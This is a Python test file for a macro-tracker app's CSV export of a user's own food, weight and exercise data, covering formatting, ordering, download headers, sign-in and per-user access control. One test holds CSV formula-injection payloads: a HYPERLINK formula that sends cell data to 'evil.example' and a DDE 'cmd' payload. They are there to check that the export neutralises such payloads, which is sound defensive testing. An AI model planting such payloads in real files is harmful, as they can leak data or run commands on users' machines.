"""CSV export of a person's own data."""

import csv
import io
from datetime import date, datetime

from sqlalchemy import select

from app.exports import _safe
from app.models import Activity, Meal, MealItem, User, WeightEntry
from tests.helpers import HTMX, item_form


def rows_of(response) -> list[list[str]]:
    return list(csv.reader(io.StringIO(response.content.decode("utf-8-sig"))))


def my_owner(client, email: str = "me@example.com") -> str:
    """The owner id of a signed-in test person (the default is the `logged_in` fixture's)."""
    with client.app.state.session_factory() as session:
        return session.scalar(select(User).where(User.email == email)).owner


def add(client, *objects) -> None:
    with client.app.state.session_factory() as session:
        session.add_all(objects)
        session.commit()


def meal_for(owner: str, *, raw_text="2 eggs", name="Boiled egg", slot="breakfast", created=datetime(2026, 1, 5, 3, 12)):
    item = MealItem(name=name, quantity=2, unit="piece", grams=100, calories=155, protein_g=13, carbs_g=1, fat_g=11)
    return Meal(owner=owner, eaten_on=date(2026, 1, 5), raw_text=raw_text, slot=slot, created_at=created, items=[item])


# --- the food log ---

def test_the_food_log_has_one_row_per_food_with_the_macros(logged_in):
    add(logged_in, meal_for(my_owner(logged_in)))
    header, row = rows_of(logged_in.get("/account/export/food.csv"))
    assert header == ["Date", "Time", "Meal", "What you typed", "Food", "Quantity", "Unit", "Grams",
                      "Calories", "Protein (g)", "Carbs (g)", "Fat (g)"]
    assert row == ["2026-01-05", "08:42", "Breakfast", "2 eggs", "Boiled egg", "2.0", "piece", "100.0",
                   "155.0", "13.0", "1.0", "11.0"]  # 03:12 UTC is 08:42 in India


def test_a_meal_with_several_foods_gets_a_row_for_each(logged_in):
    form = item_form(day=logged_in.app.state.settings.today().isoformat(), raw_text="egg and toast")
    two = {key: [value, value] for key, value in form.items() if key not in ("day", "raw_text")}
    two["name"] = ["Boiled egg", "Toast"]
    assert logged_in.post("/meals", data={**two, "day": form["day"], "raw_text": form["raw_text"]}, headers=HTMX).status_code == 204
    _, first, second = rows_of(logged_in.get("/account/export/food.csv"))
    assert (first[3], first[4]) == ("egg and toast", "Boiled egg") and (second[3], second[4]) == ("egg and toast", "Toast")


def test_meals_come_out_in_the_order_they_were_eaten(logged_in):
    owner = my_owner(logged_in)
    late = meal_for(owner, raw_text="dinner", created=datetime(2026, 1, 5, 15, 0))
    early = meal_for(owner, raw_text="breakfast", created=datetime(2026, 1, 5, 3, 0))
    add(logged_in, late, early)
    assert [row[3] for row in rows_of(logged_in.get("/account/export/food.csv"))[1:]] == ["breakfast", "dinner"]


def test_a_meal_with_no_label_has_an_empty_meal_cell(logged_in):
    add(logged_in, meal_for(my_owner(logged_in), slot=None))
    assert rows_of(logged_in.get("/account/export/food.csv"))[1][2] == ""


def test_an_empty_log_is_just_the_header_row(logged_in):
    assert len(rows_of(logged_in.get("/account/export/food.csv"))) == 1


# --- spreadsheet friendliness ---

def test_the_file_starts_with_a_byte_order_mark_and_keeps_hindi_text_intact(logged_in):
    add(logged_in, meal_for(my_owner(logged_in), raw_text="दो रोटी और दाल", name="रोटी"))
    response = logged_in.get("/account/export/food.csv")
    assert response.content.startswith(b"\xef\xbb\xbf")  # Excel needs this to read UTF-8
    row = rows_of(response)[1]
    assert row[3] == "दो रोटी और दाल" and row[4] == "रोटी"


def test_text_that_looks_like_a_formula_is_neutralised(logged_in):
    evil = '=HYPERLINK("http://evil.example/?x="&A1,"click")'
    add(logged_in, meal_for(my_owner(logged_in), raw_text=evil, name="+cmd|' /C calc'!A0"))
    row = rows_of(logged_in.get("/account/export/food.csv"))[1]
    assert row[3] == "'" + evil and row[4].startswith("'+cmd")


def test_ordinary_text_and_numbers_are_left_alone():
    assert _safe("2 roti") == "2 roti" and _safe(72.5) == 72.5 and _safe(-1.5) == -1.5 and _safe("") == ""
    for starter in "=+-@":
        assert _safe(f"{starter}1") == f"'{starter}1"


# --- the other files ---

def test_the_weight_file_lists_each_weigh_in_oldest_first(logged_in):
    owner = my_owner(logged_in)
    add(logged_in, WeightEntry(owner=owner, day=date(2026, 1, 9), weight_kg=79.8),
        WeightEntry(owner=owner, day=date(2026, 1, 2), weight_kg=80.4))
    assert rows_of(logged_in.get("/account/export/weight.csv")) == [
        ["Date", "Weight (kg)"], ["2026-01-02", "80.4"], ["2026-01-09", "79.8"]]


def test_the_exercise_file_uses_the_activity_name_not_the_internal_key(logged_in):
    add(logged_in, Activity(owner=my_owner(logged_in), day=date(2026, 1, 5), kind="gym", minutes=45, calories=262.4))
    assert rows_of(logged_in.get("/account/export/activity.csv")) == [
        ["Date", "Activity", "Minutes", "Calories burned"], ["2026-01-05", "Gym / strength training", "45", "262"]]


# --- the download itself ---

def test_it_downloads_as_a_dated_csv_attachment_that_is_never_cached(logged_in):
    response = logged_in.get("/account/export/food.csv")
    today = logged_in.app.state.settings.today().isoformat()
    assert response.status_code == 200
    assert response.headers["content-type"].startswith("text/csv")
    assert response.headers["content-disposition"] == f'attachment; filename="macro-tracker-food-{today}.csv"'
    assert response.headers["cache-control"] == "no-store"


def test_an_unknown_file_is_not_found(logged_in):
    assert logged_in.get("/account/export/passwords.csv").status_code == 404


def test_you_must_be_signed_in(client):
    response = client.get("/account/export/food.csv")
    assert response.status_code == 303 and response.headers["location"].startswith("/login")


def test_nobody_can_download_somebody_elses_data(browser_for):
    priya, rahul = browser_for("priya@example.com"), browser_for("rahul@example.com")
    add(priya, meal_for(my_owner(priya, "priya@example.com"), raw_text="priya's secret thali"))
    assert len(rows_of(priya.get("/account/export/food.csv"))) == 2
    assert "secret" not in rahul.get("/account/export/food.csv").content.decode("utf-8-sig")
    assert len(rows_of(rahul.get("/account/export/food.csv"))) == 1


# --- the account page ---

def test_the_account_page_offers_each_download(logged_in):
    page = logged_in.get("/account").text
    for kind in ("food", "weight", "activity"):
        assert f'href="/account/export/{kind}.csv"' in page
    assert "Download my data" in page
